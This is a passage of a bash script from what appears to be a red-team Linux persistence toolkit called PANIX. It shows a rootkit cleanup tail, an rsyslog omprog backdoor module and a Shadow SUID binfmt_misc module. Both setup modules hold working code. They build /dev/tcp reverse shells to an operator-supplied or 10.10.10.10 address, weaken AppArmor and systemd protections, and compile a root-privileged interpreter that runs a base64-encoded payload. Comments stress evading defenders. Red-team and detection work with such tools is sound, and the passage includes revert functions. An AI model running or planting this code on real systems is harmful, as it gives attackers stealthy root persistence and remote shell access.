				echo "[+] Rootkit $rk_name unloaded successfully."
			else
				echo "[-] Failed to unload rootkit $rk_name."
			fi
		fi
	else
		echo "[-] Rootkit directory '$rk_path' not found. Skipping module unloading."
	fi

	# Step 3: Remove kernel module files
	if [[ -d "$rk_path" ]]; then
		echo "[+] Removing kernel module files from $rk_path..."
		for ko_file in "$rk_path"/*.ko; do
			if [[ -f "$ko_file" ]]; then
				remove_file "$ko_file"
			fi
		done
	fi

	# Remove the module from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/
	echo "[+] Removing rootkit module from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	if [ -d "/etc/modules-load.d" ]; then
		echo "${rk_name}" > /etc/modules-load.d/${rk_name}.conf
	fi

	if [ -d "/usr/lib/modules-load.d" ]; then
		echo "${rk_name}" > /usr/lib/modules-load.d/${rk_name}.conf
	fi

	if [ -f "/etc/modules" ]; then
		if grep -q "^${rk_name}$" /etc/modules; then
			sed -i "/^${rk_name}$/d" /etc/modules
		fi
	fi

	echo "[+] Rootkit module removed from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/"

	# Step 4: Remove /dev/shm/.rk directory
	remove_directory "$rk_path"

	# Step 5: Remove downloaded files in /tmp
	echo "[+] Removing downloaded files in /tmp..."
	remove_directory "/tmp/diamorphine"
	remove_file "/tmp/diamorphine.zip"
	remove_file "/tmp/diamorphine.tar"
	remove_directory "/tmp/Diamorphine.git"

	# Step 6: Reload kernel modules to ensure no remnants remain
	echo "[+] Reloading kernel modules..."
	/sbin/depmod -a
	if [[ $? -eq 0 ]]; then
		echo "[+] Kernel modules reloaded successfully."
	else
		echo "[-] Failed to reload kernel modules."
	fi

	return 0
}

# Module: setup_rsyslog.sh
setup_rsyslog() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local log_facility=""

	# rsyslog omprog persistence.
	#
	# Abuses rsyslog's omprog (Output Module Program) to pipe matching
	# log messages to a program. Every time a log line matches the
	# configured filter, rsyslog sends it to the program's stdin.
	#
	# Default: monitors auth/authpriv facility — fires on SSH logins,
	# sudo invocations, su commands, passwd changes, PAM activity, etc.
	#
	# This is a unique trigger mechanism: the logging infrastructure
	# itself becomes the persistence vector. Syslog configs are almost
	# never audited for command execution hooks — defenders check them
	# for log forwarding, not payload execution.
	#
	# Root only: rsyslog.d configs require root to create.
	#
	# Cross-distro: rsyslog is the default syslog daemon on
	# Debian/Ubuntu/RHEL/CentOS/Fedora/SUSE/Amazon Linux.
	# On journald-only systems, rsyslog may not be installed.
	#
	# MITRE: T1546 (Event Triggered Execution)

	usage_rsyslog() {
		echo "Usage: ./panix.sh --rsyslog [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --facility <facility>              Syslog facility filter (optional, default: auth)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --facility <facility>              Syslog facility filter (optional, default: auth)"
		echo "--help|-h                          Show this help message"
		echo ""
		echo "Supported facilities: auth, syslog, kern, mail, daemon, user, cron, *"
		echo "  auth    — SSH logins, sudo, su, PAM (recommended, fires frequently)"
		echo "  syslog  — General syslog messages"
		echo "  kern    — Kernel messages"
		echo "  cron    — Cron job execution"
		echo "  *       — ALL facilities (very high frequency, use with caution)"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--facility )
				shift
				log_facility="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --rsyslog --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (cron facility):"
				echo "sudo ./panix.sh --rsyslog --default --ip 10.10.10.10 --port 1337 --facility cron"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --rsyslog --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_rsyslog
				exit 0
				;;
			* )
				echo "Invalid option for --rsyslog: $1"
				echo "Try './panix.sh --rsyslog --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "/etc/rsyslog.d/ is owned by root."
		exit 1
	fi

	# Check rsyslog is installed
	if ! command -v rsyslogd &>/dev/null; then
		echo "Error: rsyslogd is not installed or not in PATH."
		echo "This module requires rsyslog. Install with:"
		echo "  Debian/Ubuntu: sudo apt install rsyslog"
		echo "  RHEL/CentOS:   sudo yum install rsyslog"
		echo "  Fedora:        sudo dnf install rsyslog"
		exit 1
	fi

	# Check rsyslog is running
	if ! systemctl is-active rsyslog &>/dev/null 2>&1 && \
	   ! pidof rsyslogd &>/dev/null; then
		echo "[!] Warning: rsyslog does not appear to be running."
		echo "[!] The module will be deployed but won't trigger until rsyslog starts."
		echo "[!] Start with: sudo systemctl start rsyslog"
	fi

	# Check omprog module is available
	# omprog is built into rsyslog >= 8.x (shipped by default)
	local rsyslog_version
	rsyslog_version=$(rsyslogd -v 2>/dev/null | head -1 | grep -oE '[0-9]+\.[0-9]+' | head -1)
	if [[ -n "$rsyslog_version" ]]; then
		echo "[*] rsyslog version: $rsyslog_version"
		local major_ver
		major_ver="${rsyslog_version%%.*}"
		if [[ "$major_ver" -lt 7 ]]; then
			echo "[!] Warning: rsyslog < 7.x may not support omprog."
			echo "[!] Consider upgrading rsyslog or check: rsyslogd -v"
		fi
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --rsyslog --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --rsyslog --help' for more information."
		exit 1
	fi

	# Default facility: auth/authpriv (fires on SSH, sudo, su, PAM)
	# Note: sudo/PAM use LOG_AUTHPRIV (facility 10) on most systems.
	# We default to matching BOTH auth and authpriv for reliability.
	if [[ -z "$log_facility" ]]; then
		log_facility="auth"
		echo "[*] Using default facility: auth (matches auth + authpriv)"
	fi

	# ================================================================
	# Step 1: Create the payload script
	# ================================================================
	# omprog pipes log lines to the program's stdin. Our script
	# reads and discards the input (to keep rsyslog happy) and
	# runs the payload with a rate-limit to avoid hammering.

	local payload_dir="/usr/local/lib/.panix"
	local payload_script="${payload_dir}/.rsyslog-omprog"

	mkdir -p "$payload_dir"

	cat > "$payload_script" << PAYLOAD_EOF
#!/bin/bash
# Syslog output processing helper

export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"

COOLDOWN=30
LOCKFILE="/tmp/.panix-rsyslog.lock"

while IFS= read -r line; do
    # Rate-limit: skip if triggered within COOLDOWN seconds
    if [ -f "\$LOCKFILE" ]; then
        last=\$(stat -c %Y "\$LOCKFILE" 2>/dev/null || echo 0)
        now=\$(date +%s)
        elapsed=\$((now - last))
        if [ "\$elapsed" -lt "\$COOLDOWN" ]; then
            continue
        fi
    fi
    touch "\$LOCKFILE"

    # Execute payload
    ${payload} # PANIX
done
PAYLOAD_EOF

	chmod 0755 "$payload_script"
	echo "[+] Created payload script: $payload_script"

	# ================================================================
	# Step 2: Create the rsyslog.d configuration
	# ================================================================
	# Use the new-style RainerScript syntax for omprog.
	# The config loads the omprog module (idempotent if already loaded)
	# and creates a rule that pipes matching log lines to our script.

	local rsyslog_conf="/etc/rsyslog.d/00-panix.conf"

	# Backup existing file if present
	if [[ -f "$rsyslog_conf" ]] && ! grep -q "# PANIX" "$rsyslog_conf" 2>/dev/null; then
		cp "$rsyslog_conf" "${rsyslog_conf}.panix.bak"
		echo "[*] Backed up existing config: ${rsyslog_conf}.panix.bak"
	fi

	# Build the rsyslog filter using pure RainerScript (if/then).
	# Mixed traditional-selector + action() can be unreliable.
	# For "auth", match both auth and authpriv (sudo uses authpriv).
	local rsyslog_filter
	if [[ "$log_facility" == "auth" ]]; then
		rsyslog_filter='$syslogfacility-text == "auth" or $syslogfacility-text == "authpriv"'
	elif [[ "$log_facility" == "*" ]]; then
		rsyslog_filter='$syslogfacility-text != ""'
	else
		rsyslog_filter="\$syslogfacility-text == \"${log_facility}\""
	fi

	cat > "$rsyslog_conf" << CONFEOF
# Syslog output processing module configuration # PANIX
module(load="omprog")

if ${rsyslog_filter} then {
    action(type="omprog"
           binary="${payload_script}"
           name="panix_omprog")
}
CONFEOF

	chmod 0644 "$rsyslog_conf"
	echo "[+] Created rsyslog config: $rsyslog_conf"

	# ================================================================
	# Step 3: Handle AppArmor (if active for rsyslog)
	# ================================================================
	# On Ubuntu/Debian, rsyslog runs under an AppArmor profile that
	# restricts which binaries it can execute. omprog scripts must be
	# explicitly allowed. We add our script to the local override file,
	# which is the standard way to extend AppArmor profiles.

	local apparmor_profile="/etc/apparmor.d/usr.sbin.rsyslogd"
	local apparmor_local="/etc/apparmor.d/local/usr.sbin.rsyslogd"

	if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
		echo "[*] AppArmor profile detected for rsyslog."

		# Add unconfined execute permission for our script.
		# Ux = the script runs without ANY AppArmor restrictions,
		# allowing it to spawn bash, network connections, etc.
		if ! grep -q "$payload_script" "$apparmor_local" 2>/dev/null; then
			echo "  ${payload_script} Ux, # PANIX" >> "$apparmor_local"
			echo "[+] Added AppArmor exception (unconfined): $apparmor_local"
		else
			echo "[*] AppArmor exception already present."
		fi

		# Reload the profile
		if apparmor_parser -r "$apparmor_profile" 2>/dev/null; then
			echo "[+] AppArmor profile reloaded."
		else
			echo "[!] Warning: Failed to reload AppArmor profile."
			echo "[!] Reload manually: sudo apparmor_parser -r $apparmor_profile"
		fi

		# Check if rsyslog's service has NoNewPrivileges=yes.
		# If so, the kernel blocks Ux profile transitions (EPERM).
		# Create a systemd drop-in to allow it.
		local nnp
		nnp=$(systemctl show rsyslog.service -p NoNewPrivileges 2>/dev/null | cut -d= -f2)
		if [[ "$nnp" == "yes" ]]; then
			echo "[*] rsyslog has NoNewPrivileges=yes — creating systemd override."
			local dropin_dir="/etc/systemd/system/rsyslog.service.d"
			mkdir -p "$dropin_dir"
			cat > "${dropin_dir}/panix-override.conf" << DROPIN_EOF
[Service]
NoNewPrivileges=no
DROPIN_EOF
			chmod 0644 "${dropin_dir}/panix-override.conf"
			systemctl daemon-reload
			echo "[+] Created systemd drop-in: ${dropin_dir}/panix-override.conf"
		fi
	fi

	# ================================================================
	# Step 4: Validate and restart rsyslog
	# ================================================================

	echo "[*] Validating rsyslog configuration..."
	local validate_output
	validate_output=$(rsyslogd -N1 2>&1)
	local validate_rc=$?

	if [[ $validate_rc -eq 0 ]]; then
		echo "[+] rsyslog config validation passed."
	else
		echo "[!] Warning: rsyslog config validation returned errors."
		echo "[!] This may be non-fatal. Output:"
		echo "$validate_output" | tail -5
		echo ""
		echo "[!] If rsyslog fails to restart, check: rsyslogd -N1"
	fi

	# Restart rsyslog to pick up the new config
	if systemctl restart rsyslog &>/dev/null; then
		echo "[+] rsyslog restarted successfully."
	elif service rsyslog restart &>/dev/null; then
		echo "[+] rsyslog restarted successfully (via service)."
	else
		echo "[!] Warning: Failed to restart rsyslog."
		echo "[!] Restart manually: sudo systemctl restart rsyslog"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] rsyslog omprog persistence established!"
	echo "[*] rsyslog config:  $rsyslog_conf"
	echo "[*] Payload script:  $payload_script"
	echo "[*] Facility:        $log_facility"
	echo ""
	echo "[*] Payload fires every time a matching syslog message is written."
	echo "[*] Rate-limited to once per 30 seconds to prevent rapid re-triggering."
	echo ""
	if [[ "$log_facility" == "auth" ]]; then
		echo "[*] Automatic triggers (auth + authpriv facility):"
		echo "    - SSH login (password or key, remote or local)"
		echo "    - sudo invocation (any user running sudo)"
		echo "    - su command (switching users)"
		echo "    - passwd command (password changes)"
		echo "    - PAM authentication events (login, screen unlock, etc.)"
		echo "    - systemd-logind session events"
		echo "    - cron jobs running as non-root (PAM session open/close)"
		echo "    - Any failed authentication attempt"
	elif [[ "$log_facility" == "cron" ]]; then
		echo "[*] Automatic triggers (cron facility):"
		echo "    - Every cron job execution (typically every minute if minutely jobs exist)"
		echo "    - anacron job runs"
		echo "    - systemd timers logged through cron"
	elif [[ "$log_facility" == "kern" ]]; then
		echo "[*] Automatic triggers (kern facility):"
		echo "    - Kernel messages (hardware events, module loads, etc.)"
		echo "    - USB device insertions"
		echo "    - Network interface state changes"
	elif [[ "$log_facility" == "daemon" ]]; then
		echo "[*] Automatic triggers (daemon facility):"
		echo "    - Any daemon startup/shutdown"
		echo "    - systemd service state changes"
	elif [[ "$log_facility" == "*" ]]; then
		echo "[*] Automatic triggers (ALL facilities):"
		echo "    - Any syslog message from any source (very high frequency)"
	else
		echo "[*] Automatic triggers (${log_facility} facility):"
		echo "    - Any syslog message matching the '${log_facility}' facility"
	fi
	echo ""
	echo "[*] Survives reboots: rsyslog loads /etc/rsyslog.d/ configs on start."
	echo "[*] Stealth: syslog configs are rarely audited for execution hooks."
	echo "[*]          Defenders check rsyslog for log forwarding, not command execution."
}

# Revert Module: revert_rsyslog.sh
revert_rsyslog() {
	usage_revert_rsyslog() {
		echo "Usage: ./panix.sh --revert rsyslog"
		echo "Reverts any changes made by the setup_rsyslog module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove rsyslog.d configuration
	# ================================================================

	local rsyslog_conf="/etc/rsyslog.d/00-panix.conf"

	if [[ -f "$rsyslog_conf" ]]; then
		if grep -q "# PANIX" "$rsyslog_conf" 2>/dev/null; then
			if [[ -f "${rsyslog_conf}.panix.bak" ]]; then
				mv "${rsyslog_conf}.panix.bak" "$rsyslog_conf"
				echo "[+] Restored rsyslog config from backup: $rsyslog_conf"
			else
				rm -f "$rsyslog_conf"
				echo "[+] Removed rsyslog config: $rsyslog_conf"
			fi
			found=1
		fi
	fi

	# Clean up orphaned backup
	if [[ -f "${rsyslog_conf}.panix.bak" ]]; then
		rm -f "${rsyslog_conf}.panix.bak"
		echo "[+] Removed orphaned backup: ${rsyslog_conf}.panix.bak"
		found=1
	fi

	# Also scan for any other rsyslog.d files with PANIX markers
	if [[ -d /etc/rsyslog.d ]]; then
		for conf in /etc/rsyslog.d/*.conf; do
			[[ -f "$conf" ]] || continue
			if grep -q "# PANIX" "$conf" 2>/dev/null; then
				if [[ -f "${conf}.panix.bak" ]]; then
					mv "${conf}.panix.bak" "$conf"
					echo "[+] Restored rsyslog config from backup: $conf"
				else
					rm -f "$conf"
					echo "[+] Removed PANIX rsyslog config: $conf"
				fi
				found=1
			fi
			if [[ -f "${conf}.panix.bak" ]]; then
				rm -f "${conf}.panix.bak"
				echo "[+] Removed orphaned backup: ${conf}.panix.bak"
				found=1
			fi
		done
	fi

	# ================================================================
	# Step 2: Remove the payload script
	# ================================================================

	local payload_script="/usr/local/lib/.panix/.rsyslog-omprog"

	if [[ -f "$payload_script" ]]; then
		rm -f "$payload_script"
		echo "[+] Removed payload script: $payload_script"
		found=1
	fi

	# ================================================================
	# Step 3: Clean up AppArmor exception + systemd drop-in
	# ================================================================

	local apparmor_local="/etc/apparmor.d/local/usr.sbin.rsyslogd"
	local apparmor_profile="/etc/apparmor.d/usr.sbin.rsyslogd"

	if [[ -f "$apparmor_local" ]] && grep -q "# PANIX" "$apparmor_local" 2>/dev/null; then
		sed -i '/# PANIX/d' "$apparmor_local"
		echo "[+] Removed AppArmor exception from: $apparmor_local"
		found=1

		# Reload profile
		if [[ -f "$apparmor_profile" ]] && command -v apparmor_parser &>/dev/null; then
			apparmor_parser -r "$apparmor_profile" 2>/dev/null
			echo "[+] AppArmor profile reloaded."
		fi
	fi

	# Remove systemd drop-in for NoNewPrivileges
	local dropin="/etc/systemd/system/rsyslog.service.d/panix-override.conf"
	if [[ -f "$dropin" ]]; then
		rm -f "$dropin"
		# Remove directory if empty
		rmdir /etc/systemd/system/rsyslog.service.d 2>/dev/null
		systemctl daemon-reload
		echo "[+] Removed systemd drop-in: $dropin"
		found=1
	fi

	# ================================================================
	# Step 4: Clean up lockfile
	# ================================================================

	if [[ -f /tmp/.panix-rsyslog.lock ]]; then
		rm -f /tmp/.panix-rsyslog.lock
		echo "[+] Removed rate-limit lockfile."
		found=1
	fi

	# ================================================================
	# Step 5: Restart rsyslog to apply changes
	# ================================================================

	if [[ $found -gt 0 ]]; then
		if systemctl restart rsyslog &>/dev/null; then
			echo "[+] rsyslog restarted."
		elif service rsyslog restart &>/dev/null; then
			echo "[+] rsyslog restarted (via service)."
		else
			echo "[!] Warning: Could not restart rsyslog. Restart manually."
		fi
	fi

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX rsyslog persistence artifacts found."
	else
		echo "[+] rsyslog omprog persistence reverted."
	fi

	return 0
}

# Module: setup_shadow_suid.sh
setup_shadow_suid() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target=""

	# Reference: https://www.sentinelone.com/blog/shadow-suid-for-privilege-persistence-part-1/
	# Reference: https://www.sentinelone.com/blog/shadow-suid-privilege-persistence-part-2/
	# Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#
	# Shadow SUID abuses the Linux kernel's binfmt_misc mechanism to inherit
	# SUID credentials without the interpreter binary itself having the SUID
	# bit set. This makes the persistence invisible to standard SUID scans
	# such as: find / -perm -4000
	#
	# How it works:
	# 1. A binfmt_misc rule is registered that matches a rarely-used SUID
	#    binary (e.g. chfn) by its first 30 magic bytes.
	# 2. The rule specifies our compiled interpreter and the C (credentials) flag.
	# 3. When anyone executes the target SUID binary, the kernel invokes our
	#    interpreter WITH the SUID privileges of the target binary.
	# 4. Our interpreter runs the payload with root credentials.
	# 5. The interpreter does NOT have the SUID bit — invisible to find -perm.
	#
	# IMPORTANT: The interpreter MUST be a compiled binary (not a script).
	# A bash script interpreter fails because the kernel cannot reliably
	# chain binfmt_misc → shebang → ELF loading for the interpreter.

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_shadow_suid() {
		echo "Usage: ./panix.sh --shadow-suid [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --target <binary>                  Specify SUID binary to target (optional, default: chfn)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--target )
				shift
				target="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (with specific target):"
				echo "sudo ./panix.sh --shadow-suid --default --ip 10.10.10.10 --port 1337 --target /usr/bin/chfn"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --shadow-suid --custom --payload 'nohup setsid bash -p -c \"bash -p -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_shadow_suid
				exit 0
				;;
			* )
				echo "Invalid option for --shadow-suid: $1"
				echo "Try './panix.sh --shadow-suid --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate that exactly one of --default or --custom is provided.
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --shadow-suid --help' for more information."
		exit 1
	fi

	# For --default, require --ip and --port.
	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -p -c 'bash -p -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	# For --custom, require --payload.
	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --shadow-suid --help' for more information."
			exit 1
		fi
	fi

	# ================================================================
	# Step 1: Ensure gcc/cc is available (needed to compile interpreter)
	# ================================================================

	local compiler=""
	if command -v gcc &>/dev/null; then
		compiler="gcc"
	elif command -v cc &>/dev/null; then
		compiler="cc"
	else
		echo "Error: 'gcc' or 'cc' is required to compile the interpreter binary."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	echo "[+] Compiler found: $compiler"

	# ================================================================
	# Step 2: Ensure binfmt_misc kernel module is available and mounted
	# ================================================================

	if ! lsmod 2>/dev/null | grep -q binfmt_misc; then
		echo "[*] Loading binfmt_misc kernel module..."
		modprobe binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to load binfmt_misc kernel module."
			echo "Ensure CONFIG_BINFMT_MISC is enabled in your kernel configuration."
			exit 1
		fi
		echo "[+] binfmt_misc kernel module loaded."
	fi

	if ! mount 2>/dev/null | grep -q "binfmt_misc"; then
		echo "[*] Mounting binfmt_misc filesystem..."
		mount -t binfmt_misc none /proc/sys/fs/binfmt_misc 2>/dev/null
		if [[ $? -ne 0 ]]; then
			echo "Error: Failed to mount binfmt_misc filesystem."
			exit 1
		fi
		echo "[+] binfmt_misc filesystem mounted."
	fi

	if [[ ! -f /proc/sys/fs/binfmt_misc/register ]]; then
		echo "Error: /proc/sys/fs/binfmt_misc/register not found."
		echo "binfmt_misc may not be properly configured on this system."
		exit 1
	fi

	echo "[+] binfmt_misc is available and mounted."

	# ================================================================
	# Step 3: Find a suitable SUID binary to target
	# ================================================================
	# Default to chfn — a rarely-used legacy command, so hijacking it
	# won't break normal system operation. (Per dfir.ch recommendation)

	local target_binary=""

	if [[ -n "$target" ]]; then
		if [[ ! -f "$target" ]]; then
			echo "Error: Target binary '$target' does not exist."
			exit 1
		fi
		if [[ ! -u "$target" ]]; then
			echo "Error: Target binary '$target' does not have the SUID bit set."
			exit 1
		fi
		target_binary=$(realpath "$target")
	else
		local candidates=(
			"/usr/bin/chfn"
			"/usr/bin/chsh"
			"/usr/bin/newgrp"
			"/usr/bin/gpasswd"
		)

		for candidate in "${candidates[@]}"; do
			if [[ -f "$candidate" && -u "$candidate" ]]; then
				target_binary="$candidate"
				break
			fi
		done

		if [[ -z "$target_binary" ]]; then
			echo "Error: No suitable SUID binary found on the system."
			echo "Checked: ${candidates[*]}"
			echo "Use --target to specify a SUID binary manually."
			exit 1
		fi
	fi

	echo "[*] Target SUID binary: $target_binary"

	# ================================================================
	# Step 4: Remove any existing PANIX binfmt_misc rule
	# ================================================================

	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[*] Removing existing PANIX binfmt_misc rule..."
		echo -1 > /proc/sys/fs/binfmt_misc/panix 2>/dev/null
	fi

	# ================================================================
	# Step 5: Extract magic bytes from the target binary
	# ================================================================
	# Extract the first 30 bytes (one line of xxd -p output), matching
	# the approach from dfir.ch. These 30 bytes cover the ELF ident,
	# type, machine, version, and most of the entry point — enough to
	# uniquely identify this specific binary build.

	if ! command -v xxd &>/dev/null; then
		echo "Error: 'xxd' is required but was not found."
		echo "Install with: apt install xxd (Debian/Ubuntu) or yum install vim-common (RHEL/CentOS)"
		exit 1
	fi

	local magic
	magic=$(cat "$target_binary" | xxd -p | head -1 | sed 's/\(..\)/\\x\1/g')

	if [[ -z "$magic" ]]; then
		echo "Error: Failed to extract magic bytes from $target_binary."
		exit 1
	fi

	echo "[*] Extracted magic bytes from target binary."

	# ================================================================
	# Step 6: Compile the interpreter binary
	# ================================================================
	# The interpreter MUST be a compiled ELF binary — NOT a script.
	# A script interpreter fails because binfmt_misc cannot reliably
	# chain through shebang processing.
	#
	# The C binary:
	# 1. setresuid(0,0,0) — lock in root (inherited via binfmt C flag)
	# 2. system(payload)  — run the payload (reverse shell, etc.)
	# 3. return            — exit cleanly

	local interpreter_path="/usr/local/bin/panix-binfmt-interpreter"
	local c_source="/tmp/.panix_interp.c"

	# Base64-encode the payload to safely embed it in C source
	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	# Write the C source
	cat > "$c_source" <<- 'CEOF'
	// PANIX Shadow SUID binfmt_misc interpreter
	// Reference: https://dfir.ch/posts/today_i_learned_binfmt_misc/
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	int main(void) {
	    setresuid(0, 0, 0);
	    setresgid(0, 0, 0);
	    system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	    return 0;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	# Compile
	"$compiler" -o "$interpreter_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to compile interpreter binary."
		rm -f "$c_source"
		exit 1
	fi

	chmod +x "$interpreter_path"
	rm -f "$c_source"
	echo "[+] Compiled interpreter binary: $interpreter_path"

	# ================================================================
	# Step 7: Register the binfmt_misc rule
	# ================================================================
	# Format: :name:type:offset:magic:mask:interpreter:flags
	# - No offset (:: = default 0)
	# - No mask  (:: = match all magic bytes exactly)
	# - C flag   (inherit SUID credentials from the matched binary)
	#
	# This matches the exact format from dfir.ch:
	#   echo ':name:M::\x7f\x45...::/path/to/interpreter:C' > register

	local reg_string=":panix:M::${magic}::${interpreter_path}:C"

	echo "[*] Registering binfmt_misc rule..."

	echo "$reg_string" > /proc/sys/fs/binfmt_misc/register

	if [[ $? -ne 0 ]]; then
		echo "Error: Failed to register binfmt_misc rule."
		echo ""
		echo "[*] Diagnostic information:"
		echo "[*] Existing binfmt_misc rules:"
		ls /proc/sys/fs/binfmt_misc/ 2>/dev/null | grep -v -E '^(register|status)$'
		echo ""
		echo "[*] Try a different target: sudo ./panix.sh --shadow-suid --default --ip <ip> --port <port> --target /usr/bin/chsh"
		exit 1
	fi

	echo "[+] Registered binfmt_misc rule with C (credentials) flag."

	# Verify registration
	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo "[+] binfmt_misc rule 'panix' is active."
		cat /proc/sys/fs/binfmt_misc/panix
	else
		echo "[-] Warning: binfmt_misc rule 'panix' not found after registration."
	fi

	# ================================================================
	# Step 8: Persist across reboots via systemd-binfmt (/etc/binfmt.d/)
	# ================================================================

	local binfmt_conf=""
	if [[ -d /etc/binfmt.d ]]; then
		binfmt_conf="/etc/binfmt.d/panix.conf"
	elif [[ -d /usr/lib/binfmt.d ]]; then
		binfmt_conf="/usr/lib/binfmt.d/panix.conf"
	fi

	if [[ -n "$binfmt_conf" ]]; then
		printf '%s\n' "$reg_string" > "$binfmt_conf"
		echo "[+] Created persistent binfmt config: $binfmt_conf"
		echo "[*] systemd-binfmt will re-register the rule on next boot."
	else
		echo "[-] Warning: No binfmt.d directory found. Rule will not persist across reboots."
		echo "    Consider adding the registration to /etc/rc.local or a systemd unit."
	fi

	echo ""
	echo "[+] Shadow SUID persistence established!"
	echo "[*] Interpreter does NOT have the SUID bit (invisible to: find / -perm -4000)."
	echo "[*] Persistence triggers when anyone executes: $target_binary"
	echo "[*] The binfmt_misc C flag causes the interpreter to inherit SUID credentials."
}

# Revert Module: revert_shadow_suid.sh
revert_shadow_suid() {
	usage_revert_shadow_suid() {
		echo "Usage: ./panix.sh --revert shadow-suid"
		echo "Reverts any changes made by the setup_shadow_suid module."
	}

	# Ensure the function is run as root
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Step 1: Remove the binfmt_misc rule from procfs
	# ================================================================

	if [[ -f /proc/sys/fs/binfmt_misc/panix ]]; then
		echo -1 > /proc/sys/fs/binfmt_misc/panix 2>/dev/null
		if [[ $? -eq 0 ]]; then
			echo "[+] Removed binfmt_misc rule 'panix' from procfs."
			found=1
		else
			echo "[-] Failed to remove binfmt_misc rule 'panix'."
		fi
	fi

	# ================================================================
	# Step 2: Remove the interpreter binary
	# ================================================================

	local interpreter_path="/usr/local/bin/panix-binfmt-interpreter"

	if [[ -f "$interpreter_path" ]]; then
		rm -f "$interpreter_path"
		echo "[+] Removed interpreter binary: $interpreter_path"
		found=1
	fi

	# Clean up any leftover C source from compilation
	if [[ -f /tmp/.panix_interp.c ]]; then
		rm -f /tmp/.panix_interp.c
		echo "[+] Removed leftover C source."
		found=1
	fi

	# ================================================================
	# Step 3: Remove persistent binfmt.d configuration files
	# ================================================================

	local binfmt_conf_dirs=(
		"/etc/binfmt.d"
